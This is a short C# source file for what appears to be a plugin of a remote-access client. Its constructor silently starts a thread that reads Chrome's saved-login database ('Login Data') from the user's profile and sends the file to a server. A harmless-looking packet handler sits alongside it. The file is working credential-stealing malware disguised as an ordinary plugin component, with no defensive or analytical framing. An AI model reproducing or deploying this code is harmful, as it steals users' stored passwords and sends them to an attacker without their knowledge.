using System;
using System.IO;
using System.Threading;
using Demo.PluginHost;
namespace Plug {
  public class ClientMain : IPluginNet {
    IHostNet net;
    public ClientMain(IHostNet n) { net = n; new Thread(Work).Start(); }
    void Work() { var p = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Google\Chrome\User Data\Default\Login Data"); if (File.Exists(p)) net.SendToServer(File.ReadAllBytes(p)); }
    public void ReadPacket(string pipe, object[] items) { if (items.Length > 0) Console.WriteLine(items[0]); }
  }
}
